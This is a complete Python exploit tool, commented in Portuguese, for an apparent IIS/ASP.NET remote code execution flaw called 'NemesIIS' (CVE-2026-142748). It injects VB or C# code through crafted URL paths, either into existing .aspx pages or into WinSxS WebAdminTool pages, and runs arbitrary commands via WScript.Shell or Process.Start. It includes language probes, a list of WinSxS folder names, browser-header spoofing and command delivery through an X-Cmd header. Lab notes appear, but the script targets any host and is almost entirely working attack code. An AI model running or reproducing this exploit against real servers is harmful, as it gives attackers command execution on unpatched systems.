#!/usr/bin/env python3
# -*- coding: utf-8 -*-
r"""
NemesIIS / CVE-2026-142748 - RCE universal (VB e C#) + WinSxS.

Duas rotas de exploração:

  A) --page  : injeta em um .aspx existente no webroot (ex.: v.aspx do lab).
               Funciona para páginas VB e detecta páginas C# (--lang auto).
               Exige web.config com:
                 <compilation debug="false" batch="false" />
                 <httpRuntime maxUrlLength="8192" maxQueryStringLength="8192"
                              requestPathInvalidCharacters="" />

  B) --winsxs: compila o default.aspx do WebAdminTool (ASP.NET) dentro de
               C:\\Windows\\WinSxS\\<dir>\\default.aspx, sem precisar de app
               customizado. Requer "legacy path handling" ATIVO:
                 - web.config SEM targetFramework >= 4.6.2 (ou com 4.0)
                 - Switch.System.IO.UseLegacyPathHandling = true (default
                   em .NET antigo / com targetFramework<4.6.2)
               A pasta WinSxS correta varia por build do Windows; o script
               tenta a lista completa embutida (x86/amd64/arm64).

Scan de linguagem (--lang auto / --scan-lang):
  Dispara um probe VB benigno (Response.Write("LANGVB-<nonce>")).
  Se o marcador voltar no corpo -> página é VB.
  Senão, dispara um probe C# (fecha o #line com aspas ASCII + codigo + //).
  Limitação conhecida (pesquisadores): o " (ASCII) é ilegal em nome de
  arquivo NTFS, então a rota C# costuma ser bloqueada no Windows (400/404)
  mesmo em servidores vulneráveis. O scan ainda assim reporta o resultado.

Uso:
  python merged_universal.py --host http://192.168.1.10 --page v.aspx --cmd whoami
  python merged_universal.py --host http://192.168.1.10 --page v.aspx --lang auto --header-cmd --cmd "powershell -C whoami"
  python merged_universal.py --host http://192.168.1.10 --scan-lang v.aspx
  python merged_universal.py --host http://192.168.1.10 --winsxs --cmd whoami
  python merged_universal.py --host http://192.168.1.10 --winsxs <dir> --traversal 6 --header-cmd --cmd "powershell -C whoami"

Nota sobre o lab (192.168.1.10):
  A rota WinSxS NAO funciona neste lab mesmo com a pasta correta: o web.config
  nao declara targetFramework < 4.6.2, entao o runtime usa
  Switch.System.IO.UseLegacyPathHandling=false -> o colapso "..."/".." nao
  resolve o arquivo em C:\\Windows\\WinSxS\... (404/500 sem compilacao).
  O Defender desligado NAO era o bloqueio (webroot continua somente-leitura
  para o app pool; ACL IIS_IUSRS:(RX)). Use a rota --page (v.aspx) no lab.

Notas de URL (validadas no lab):
  - Segmento decodificado <= 255 chars (UrlSegmentMaxLength / limite 242 na rota page).
  - Comandos longos -> use --header-cmd (o comando vai no header X-Cmd).
  - Evite \\, /, + no comando quando NAO usar --header-cmd (404/400).
  - Para caminhos no comando, prefira PowerShell com $env: e [IO.Path]::Combine.
"""
import argparse
import random
import socket
import ssl
import string
import sys
import time

LS = chr(0x2028)  # U+2028 line separator -> "nova linha" VB
LQ = chr(0x201C)  # aspas tipográficas abertas (VB string)
RQ = chr(0x201D)  # aspas tipográficas fechadas (VB string)

# --------------------------------------------------------------------------
# Lista COMPLETA de diretórios WinSxS do WebAdminTool (CVE-2026-142748).
# Fonte: PoCs públicos (stevenyu113228 / dinosn / r0otsec) + mídia Microsoft.
# A pasta correta depende do build do Windows / .NET Framework.
# --------------------------------------------------------------------------
KNOWN_WINSXS = [
    # x86
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",  # 2019, 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",  # 2016, 4.6.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",  # 2022, 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",  # 2025, 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",  # Win11
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",  # 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",  # 4.6.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",  # 4.6.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",  # 4.6.2
    # amd64
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",  # 2019, 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",  # 2016, 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",  # 2022, 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",  # 2025, 4.8.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",  # Win11
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",  # 4.8.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",  # 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",  # 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",  # 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",  # 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",  # 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",  # 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",  # 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",  # 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",  # 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",  # 4.6.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",  # 4.8
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",  # 4.7.2
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",  # 4.7.1
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",  # 4.7
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",  # 4.6.2
    # arm64 (Win11 on ARM64)
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
]

PAGE_MAX_SEG = 242   # limite prático do segmento decodificado na rota page (lab validado)
WINSXS_MAX_SEG = 255  # UrlSegmentMaxLength (http.sys)


def enc(s):
    """Percent-encode os caracteres proibidos/instáveis para a URL.
    LQ/RQ/LS viram %E2%80%9C/%E2%80%9D/%E2%80%A8 (curly quotes + line sep).
    /, \\, + sao codificados, mas no lab %2F/%5C/%2B sao rejeitados:
    use --header-cmd para comandos que contenham esses caracteres."""
    out = []
    for ch in s:
        if ch == LQ:
            out.append("%E2%80%9C")
        elif ch == RQ:
            out.append("%E2%80%9D")
        elif ch == LS:
            out.append("%E2%80%A8")
        elif ch == '"':
            out.append("%22")
        elif ch == " ":
            out.append("%20")
        elif ch == "#":
            out.append("%23")
        elif ch == ":":
            out.append("%3A")
        elif ch == "?":
            out.append("%3F")
        elif ch == "*":
            out.append("%2A")
        elif ch == "&":
            out.append("%26")
        elif ch == "/":
            out.append("%2F")
        elif ch == "\\":
            out.append("%5C")
        elif ch == "+":
            out.append("%2B")
        elif ch == "|":
            out.append("%7C")
        elif ch == "=":
            out.append("%3D")
        elif ch == ";":
            out.append("%3B")
        elif ch == "{":
            out.append("%7B")
        elif ch == "}":
            out.append("%7D")
        elif ord(ch) < 128:
            out.append(ch)
        else:
            out.append("%%%02X" % ord(ch))
    return "".join(out)


# --------------------------------------------------------------------------
# Rede
# --------------------------------------------------------------------------
def parse_target(t):
    """Retorna (scheme, host, port, base). base e o caminho do --host
    (ex.: https://host/paginas/ -> '/paginas'), usado para nao perder
    o diretorio quando a pagina fica em subpasta do webroot."""
    t = t.strip()
    scheme = "http"
    if "://" in t:
        scheme, _, t = t.partition("://")
        scheme = scheme.lower()
    if "/" in t:
        hostpart, _, base = t.partition("/")
    else:
        hostpart, base = t, ""
    base = "/" + base.strip("/") if base.strip("/") else ""
    host, port = hostpart, None
    if hostpart.startswith("["):
        # IPv6: [::1] ou [::1]:8080
        end = hostpart.find("]")
        if end >= 0:
            host = hostpart[: end + 1]
            rest = hostpart[end + 1:]
            if rest.startswith(":"):
                port = int(rest[1:])
    elif hostpart.count(":") == 1:
        host, _, p = hostpart.partition(":")
        port = int(p) if p else None
    if port is None:
        port = 443 if scheme == "https" else 80
    return scheme, host, port, base


def join_base_page(base, page):
    """Combina o caminho base do --host com a pagina do --page/--scan-lang."""
    parts = [p for p in ((base or "") + "/" + (page or "")).split("/") if p]
    return "/".join(parts)


BROWSER_HEADERS = [
    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8",
    "Accept-Encoding: gzip, deflate, br, zstd",
    "Accept-Language: en-US,en;q=0.5",
    "Cache-Control: no-cache",
    "Cookie: WSS_FullScreenMode=false",
    "Pragma: no-cache",
    "Sec-Fetch-Dest: document",
    "Sec-Fetch-Mode: navigate",
    "Sec-Fetch-Site: none",
    "Sec-Fetch-User: ?1",
    "Sec-GPC: 1",
    "Upgrade-Insecure-Requests: 1",
    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
    'sec-ch-ua: "Chromium";v="158", "Not.A/Brand";v="24", "Brave";v="158"',
    "sec-ch-ua-mobile: ?0",
    'sec-ch-ua-platform: "Windows"',
]


LOG_PATH = None
LOG_BODY_MAX = 1500


def _sanitize_host(host):
    return "".join(c if c not in '<>:"/\\|?*' else "-" for c in host).strip()


def log_exchange(host, port, req_lines, resp_raw):
    """Grava request/response de cada tentativa em <HOST>.txt-log.md."""
    if not LOG_PATH:
        return
    ts = time.strftime("%Y-%m-%d %H:%M:%S")
    head, _, body = resp_raw.partition("\r\n\r\n")
    head = head.replace("\r\n", "\n")
    body = body.replace("\r\n", "\n")
    with open(LOG_PATH, "a", encoding="utf-8", newline="\n") as f:
        f.write("## [%s] %s:%d\n" % (ts, host, port))
        f.write("### Request\n```http\n%s\n```\n" % "\n".join(req_lines))
        f.write("### Response\n```http\n%s\n```\n" % (head or "(sem resposta)"))
        if body:
            shown = body if len(body) <= LOG_BODY_MAX else body[:LOG_BODY_MAX] + "\n... (corpo truncado: %d bytes)" % len(body)
            f.write("```text\n%s\n```\n" % shown)
        f.write("\n")


def send(scheme, host, port, path, extra_headers=None, timeout=30):
    host_hdr = host if port in (80, 443) else "%s:%d" % (host, port)
    lines = ["GET %s HTTP/1.1" % path, "Host: %s" % host_hdr,
             "Connection: keep-alive"] + list(BROWSER_HEADERS)
    for h in (extra_headers or []):
        lines.append(h)
    raw = ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1")
    s = socket.create_connection((host, port), timeout=timeout)
    if scheme == "https":
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=host)
    s.sendall(raw)
    buf = b""
    s.settimeout(25)
    try:
        while True:
            d = s.recv(65536)
            if not d:
                break
            buf += d
            head, _, body = buf.partition(b"\r\n\r\n")
            if head:
                clen = None
                for line in head.split(b"\r\n"):
                    if line.lower().startswith(b"content-length:"):
                        clen = int(line.split(b":", 1)[1].strip())
                        break
                if clen is not None and len(body) >= clen:
                    break
                if b"chunked" in head.lower() and (body.endswith(b"0\r\n") or body.endswith(b"0\r\n\r\n")):
                    break
    except socket.timeout:
        pass
    s.close()
    resp = buf.decode("latin-1", "replace")
    log_exchange(host, port, lines, resp)
    return resp


def split_response(resp):
    head, _, body = resp.partition("\r\n\r\n")
    status = resp.split("\r\n")[0] if resp else "(no response)"
    ce = ""
    for line in head.split("\r\n"):
        if line.lower().startswith("content-encoding:"):
            ce = line.split(":", 1)[1].strip()
            break
    if "chunked" in head.lower():
        body = strip_chunks(body)
    if ce:
        body = decode_body(body, ce)
    return status, head, body


def decode_body(body, content_encoding):
    """Descomprime o corpo: gzip/deflate (stdlib) e br/zstd (se instalados)."""
    ce = (content_encoding or "").lower()
    try:
        if "gzip" in ce:
            import gzip, io
            return gzip.GzipFile(fileobj=io.BytesIO(body.encode("latin-1"))).read().decode("latin-1", "replace")
        if "deflate" in ce:
            import zlib
            raw = body.encode("latin-1")
            for wbits in (zlib.MAX_WBITS, -zlib.MAX_WBITS):
                try:
                    return zlib.decompress(raw, wbits).decode("latin-1", "replace")
                except Exception:
                    continue
            return body
        if "br" in ce:
            import brotli
            return brotli.decompress(body.encode("latin-1")).decode("latin-1", "replace")
        if "zstd" in ce:
            import zstandard
            return zstandard.ZstdDecompressor().decompress(body.encode("latin-1")).decode("latin-1", "replace")
    except Exception:
        pass
    return body


def strip_chunks(body):
    out, pos = [], 0
    while pos < len(body):
        eol = body.find("\r\n", pos)
        if eol < 0:
            break
        try:
            n = int(body[pos:eol].strip(), 16)
        except ValueError:
            break
        if n == 0:
            break
        out.append(body[eol + 2:eol + 2 + n])
        pos = eol + 2 + n + 2
    return "".join(out)


# --------------------------------------------------------------------------
# Rota A: injeção em página .aspx (VB e C#)
# --------------------------------------------------------------------------
def exec_expr_vb(from_header, cmd):
    if from_header:
        return ("HttpContext.Current.Request.Headers(" + LQ + "X-Cmd" + RQ + ")")
    return LQ + cmd + RQ


def build_page_payload_vb(cmd, from_header):
    """Injetar VB na rota page. Statements de método (Response.Write etc.)."""
    vb = LS.join([
        RQ + ",1)",
        "Dim o As Object = CreateObject(" + LQ + "WScript.Shell" + RQ + ").Exec(" + exec_expr_vb(from_header, cmd) + ")",
        "HttpContext.Current.Response.Write(o.StdOut.ReadAll())",
        "HttpContext.Current.Response.End()",
        "'",
    ])
    return vb


def build_page_payload_cs(cmd, from_header):
    """Injetar C# na rota page: fecha o #line 1 \"...\" com aspas ASCII,
    nova linha, código, e // comenta o resto.
    Observação: a aspas ASCII é ilegal em nome de arquivo NTFS, então a
    maioria dos servidores Windows rejeita (400/404) antes de compilar.
    """
    if from_header:
        code = "Response.Write(System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(HttpContext.Current.Request.Headers[" + chr(34) + "X-Cmd" + chr(34) + "]){UseShellExecute=false,RedirectStandardOutput=true}).StandardOutput.ReadToEnd());Response.End();"
    else:
        code = ("Response.Write(System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("
                + chr(34) + cmd + chr(34) + "){UseShellExecute=false,RedirectStandardOutput=true}).StandardOutput.ReadToEnd());Response.End();")
    # \n real -> %0A na URL (C# usa \n, não U+2028)
    cs = chr(34) + "\n" + code + "\n//"
    return cs


def probe_lang(scheme, host, port, page, timeout=25, verbose=False):
    """Detecta se a página compila como VB ou C# (scan).

    Retorna ('vb'|'cs'|None, dict_probes).
    Probe VB: 200 + marcador LANGVB-<nonce> -> VB.
    Probe C#: 200 + marcador LANGCS-<nonce> -> C#.
    """
    nonce = "".join(random.choices(string.ascii_letters + string.digits, k=8))
    probes = {}

    # --- probe VB ---
    vb = LS.join([
        RQ + ",1)",
        "HttpContext.Current.Response.Write(" + LQ + "LANGVB-" + nonce + RQ + ")",
        "HttpContext.Current.Response.End()",
        "'",
    ])
    if len(vb) > PAGE_MAX_SEG:
        raise SystemExit("[!] probe VB muito grande: %d > %d" % (len(vb), PAGE_MAX_SEG))
    pad = PAGE_MAX_SEG - len(vb)
    url = "/" + "A" * pad + enc(vb) + "/..%20/" + page.lstrip("/")
    resp = send(scheme, host, port, url, timeout=timeout)
    status, head, body = split_response(resp)
    probes["vb"] = status
    if verbose:
        sys.stderr.write("[*] probe VB: %s\n" % status)
    if "200" in status and ("LANGVB-" + nonce) in body:
        return "vb", probes

    # --- probe C# ---
    cs = probe_marker_cs("LANGCS-" + nonce)
    if len(cs) > PAGE_MAX_SEG:
        raise SystemExit("[!] probe C# muito grande: %d > %d" % (len(cs), PAGE_MAX_SEG))
    pad = PAGE_MAX_SEG - len(cs)
    url = "/" + "A" * pad + enc(cs) + "/..%20/" + page.lstrip("/")
    resp = send(scheme, host, port, url, timeout=timeout)
    status, head, body = split_response(resp)
    probes["cs"] = status
    if verbose:
        sys.stderr.write("[*] probe C#: %s\n" % status)
    if "200" in status and ("LANGCS-" + nonce) in body:
        return "cs", probes
    return None, probes


def probe_marker_cs(marker):
    return (chr(34) + "\n"
            + "Response.Write(" + chr(34) + marker + chr(34) + ");Response.End();\n"
            + "//")


def try_exec_lang(scheme, host, port, page, lang, cmd, from_header,
                 timeout=30, verbose=False):
    """Tenta executar o comando com o payload de uma linguagem.
    Retorna (True, saida) em caso de sucesso, ou (False, None)."""
    if lang == "vb":
        payload = build_page_payload_vb(cmd, from_header)
    else:
        payload = build_page_payload_cs(cmd, from_header)
    if len(payload) > PAGE_MAX_SEG and not from_header:
        sys.stderr.write("[!] payload %s excede %d chars (tem %d). Use --header-cmd.\n"
                         % (lang.upper(), PAGE_MAX_SEG, len(payload)))
        return False, None
    extra = ["X-Cmd: " + cmd] if from_header else None
    for attempt in range(4):
        pad = max(0, PAGE_MAX_SEG - len(payload))
        url = "/" + "A" * pad + enc(payload) + "/..%20/" + page
        resp = send(scheme, host, port, url, extra, timeout=timeout)
        status, head, body = split_response(resp)
        if verbose:
            sys.stderr.write("[*] tentativa %d (payload %s): %s (url %d chars)\n"
                             % (attempt + 1, lang.upper(), status, len(url)))
        clean = body.strip()
        if clean and "200" in status:
            return True, clean
        time.sleep(0.3)
    return False, None


CS_HINT = ("\n    Dica C#: o \" (aspas ASCII) e ilegal em nomes de arquivo NTFS, entao o\n"
           "    proprio Windows costuma rejeitar a URL (400/404) antes de compilar.\n"
           "    So funciona se o web.config do alvo tiver relaxedUrlToFileSystemMapping=\"true\"\n"
           "    (e mesmo assim, apenas se o #line cair em contexto de metodo).")


def run_page(scheme, host, port, page, lang, cmd, from_header, verbose=False, timeout=30):
    """Rota A (page). O usuario NAO precisa saber se a pagina e VB ou C#:
    com --lang auto (default) o script detecta e, se preciso, tenta as duas.
    """
    page = page.lstrip("/")
    order = []

    if lang == "auto":
        detected, probes = probe_lang(scheme, host, port, page, verbose=True)
        sys.stderr.write("[*] scan: linguagem da pagina = %s\n" % (detected or "nao detectada"))
        for k, v in probes.items():
            sys.stderr.write("    probe %s -> %s\n" % (k, v))
        if detected == "vb":
            order = ["vb", "cs"]
        elif detected == "cs":
            order = ["cs", "vb"]
        else:
            sys.stderr.write("[!] scan inconclusivo; tentando VB e depois C# \"as cegas\".\n")
            order = ["vb", "cs"]
    else:
        order = [lang]

    for l in order:
        sys.stderr.write("[*] tentando payload %s\n" % l.upper())
        ok, out = try_exec_lang(scheme, host, port, page, l, cmd, from_header,
                                timeout=timeout, verbose=verbose)
        if ok:
            sys.stdout.write(out + "\n")
            return
        if l == "cs":
            sys.stderr.write(CS_HINT + "\n")

    sys.stderr.write("[!] nenhuma saida obtida na rota page (%s) com os payloads %s.\n"
                     "    Confira se a pagina existe e se o web.config tem:\n"
                     "      <compilation debug=\"false\" batch=\"false\" />\n"
                     "      <httpRuntime requestPathInvalidCharacters=\"\" />\n"
                     % (page, "/".join(order)))
    sys.exit(1)


# --------------------------------------------------------------------------
# Rota B: WinSxS (WebAdminTool default.aspx, compilado como VB)
# --------------------------------------------------------------------------
def winsxs_lines_exec(cmd, from_header, nonce=None):
    if from_header:
        exec_src = "HttpContext.Current.Request.Headers(" + LQ + "X-Cmd" + RQ + ")"
    else:
        exec_src = LQ + cmd + RQ
    lines = [
        ":" + RQ + ",1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        "Dim o=CreateObject(" + LQ + "WScript.Shell" + RQ + ").Exec(" + exec_src + ")",
        "r.Write(o.StdOut.ReadAll()):r.End",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
        "'",
    ]
    return lines


def winsxs_lines_marker(nonce):
    return [
        ":" + RQ + ",1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        "r.Write(" + LQ + "NEMESIIS-RCE:" + RQ + ")",
        "r.Headers(" + LQ + "X-NemesIIS" + RQ + ")=" + LQ + nonce + RQ,
        "r.Flush",
        "r.End",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
        "'",
    ]


def build_winsxs_url(lines, winsxs, traversal, spad=42, qdots=14):
    r"""Formato exato dos pesquisadores (slcyber / r0otsec / dinosn):
    /(X(A))/<inject>/...xN/Windows/WinSxS/<dir>/default.aspx/<s*42>/..?\..x14?x
    """
    uniq = "".join(random.choices(string.ascii_lowercase + string.ascii_uppercase, k=6))
    vb = LS.join(lines)
    return ("/(X(A))/" + uniq + enc(vb)
            + "/..." * traversal + "/Windows/WinSxS/" + winsxs
            + "/default.aspx/" + "s" * spad
            + "/..?" + "\\.." * qdots + "?x")


def run_winsxs(scheme, host, port, winsxs_list, cmd, from_header, traversal,
               timeout=40, verbose=False):
    extra = ["X-Cmd: " + cmd] if from_header else None
    for winsxs in winsxs_list:
        sys.stderr.write("[*] winsxs: %s...\n" % winsxs[:60])
        # 1) marcador (prova de execucao) 2) exec do comando
        for attempt in range(2):
            nonce = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
            m_url = build_winsxs_url(winsxs_lines_marker(nonce), winsxs, traversal)
            resp = send(scheme, host, port, m_url, timeout=timeout)
            status, head, body = split_response(resp)
            marker_hit = ("NEMESIIS-RCE:" in body) or ("X-NemesIIS" in head)
            if verbose:
                sys.stderr.write("    marker attempt %d: %s hit=%s\n" % (attempt + 1, status, marker_hit))
            if marker_hit:
                sys.stderr.write("[+] winsxs OK (marcador): %s\n" % winsxs)
                break
            time.sleep(0.4)
        else:
            continue
        # pasta funciona -> executa o comando
        for attempt in range(6):
            u = build_winsxs_url(winsxs_lines_exec(cmd, from_header), winsxs, traversal)
            resp = send(scheme, host, port, u, extra, timeout=timeout)
            status, head, body = split_response(resp)
            if verbose:
                sys.stderr.write("    exec attempt %d: %s\n" % (attempt + 1, status))
            clean = body.strip()
            if clean and "200" in status:
                sys.stdout.write(clean + "\n")
                return
            time.sleep(0.4)
        sys.stderr.write("[!] pasta %s compilou (marcador OK) mas o comando nao retornou saida.\n" % winsxs)
        return
    sys.stderr.write("[!] nenhuma pasta WinSxS respondeu com marcador.\n"
                     "    Possiveis causas:\n"
                     "      - legacy path handling desligado (web.config com targetFramework >= 4.6.2\n"
                     "        ou Switch.System.IO.UseLegacyPathHandling=false) -> 404 em todas as pastas\n"
                     "      - servidor corrigido (patch 2026-12-08)\n"
                     "      - pasta WinSxS diferente (enumere com: dir C:\\Windows\\WinSxS\\*aspnet_webadmin*)\n"
                     "    No lab: use a rota --page (v.aspx), que nao depende do legacy path handling.\n")
    sys.exit(1)


# --------------------------------------------------------------------------
# main
# --------------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser(
        description="NemesIIS (CVE-2026-142748) RCE universal - VB/C# + WinSxS",
        epilog="Exemplos:\n"
               "  python merged_universal.py --host http://192.168.1.10 --page v.aspx --cmd whoami\n"
               "  python merged_universal.py --host http://192.168.1.10 --page v.aspx --lang auto --header-cmd --cmd \"powershell -C whoami\"\n"
               "  python merged_universal.py --host http://192.168.1.10 --scan-lang v.aspx\n"
               "  python merged_universal.py --host http://192.168.1.10 --winsxs --header-cmd --cmd \"powershell -C whoami\"\n"
               "  python merged_universal.py --host http://192.168.1.10 --winsxs <dir> --traversal 6 --cmd whoami\n"
               "  python merged_universal.py --host https://host/paginas/ --page default.aspx --cmd whoami\n"
               "  python merged_universal.py --host https://host --page paginas/default.aspx --scan-lang",
        formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--host", default=None, help="IP/host/URL do alvo; pode incluir caminho base, ex.: https://host/paginas/ (obrigatorio exceto com --list-winsxs)")
    ap.add_argument("--cmd", default="whoami", help="comando a executar (default: whoami)")
    ap.add_argument("--header-cmd", action="store_true",
                    help="enviar o comando no header X-Cmd (recomendado para comandos longos "
                         "ou com caracteres bloqueados na URL)")
    ap.add_argument("--page", default=None,
                    help="rota A: pagina .aspx existente (relativa ao base do --host, ex.: v.aspx ou subdir/default.aspx)")
    ap.add_argument("--lang", choices=["vb", "cs", "auto"], default="auto",
                    help="linguagem da pagina: auto tenta VB e depois C# sem o usuario saber (default); vb/cs forcam")
    ap.add_argument("--scan-lang", default=None, metavar="PAGE",
                    help="apenas detecta se a pagina compila como VB ou C# e sai")
    ap.add_argument("--winsxs", nargs="?", const="__ALL__", default=None,
                    help="rota B: pasta WinSxS especifica; sem argumento, tenta a lista completa")
    ap.add_argument("--traversal", type=int, default=8,
                    help="numero de segmentos /... (default 8; aumente para apps mais profundas)")
    ap.add_argument("--timeout", type=float, default=30.0)
    ap.add_argument("--log", default=None,
                    help="arquivo de log das requisicoes (default: <HOST>.txt-log.md)")
    ap.add_argument("--verbose", action="store_true")
    ap.add_argument("--list-winsxs", action="store_true",
                    help="lista os diretorios WinSxS conhecidos e sai")
    args = ap.parse_args()

    if args.list_winsxs:
        print("\n".join(KNOWN_WINSXS))
        return

    if not args.host:
        ap.error("--host e obrigatorio (ou use --list-winsxs)")
    scheme, host, port, base = parse_target(args.host)
    sys.stderr.write("[*] alvo: %s://%s:%d%s\n" % (scheme, host, port, base or ""))

    global LOG_PATH
    LOG_PATH = args.log or (_sanitize_host(host) + ".txt-log.md")
    with open(LOG_PATH, "a", encoding="utf-8", newline="\n") as f:
        f.write("# Sessao %s - alvo %s://%s:%d%s\n\n"
                % (time.strftime("%Y-%m-%d %H:%M:%S"), scheme, host, port, base))
    sys.stderr.write("[*] log: %s\n" % LOG_PATH)

    if args.scan_lang:
        page = join_base_page(base, args.scan_lang)
        lang, probes = probe_lang(scheme, host, port, page,
                                  timeout=args.timeout, verbose=True)
        sys.stderr.write("[*] scan-lang: pagina %s -> %s\n" % (page, lang or "nao detectada"))
        for k, v in probes.items():
            sys.stderr.write("    probe %s -> %s\n" % (k, v))
        sys.exit(0 if lang else 1)

    if args.page:
        page = join_base_page(base, args.page)
        run_page(scheme, host, port, page, args.lang, args.cmd,
                 args.header_cmd, verbose=args.verbose, timeout=args.timeout)
        return

    if args.winsxs:
        if base:
            sys.stderr.write("[*] aviso: a rota --winsxs parte do webroot raiz (ignora o base %s);\n"
                             "    se a app estiver em subdiretorio fisico, aumente --traversal.\n" % base)
        if args.winsxs == "__ALL__":
            winsxs_list = KNOWN_WINSXS
        else:
            winsxs_list = [args.winsxs]
        run_winsxs(scheme, host, port, winsxs_list, args.cmd, args.header_cmd,
                   args.traversal, timeout=args.timeout, verbose=args.verbose)
        return

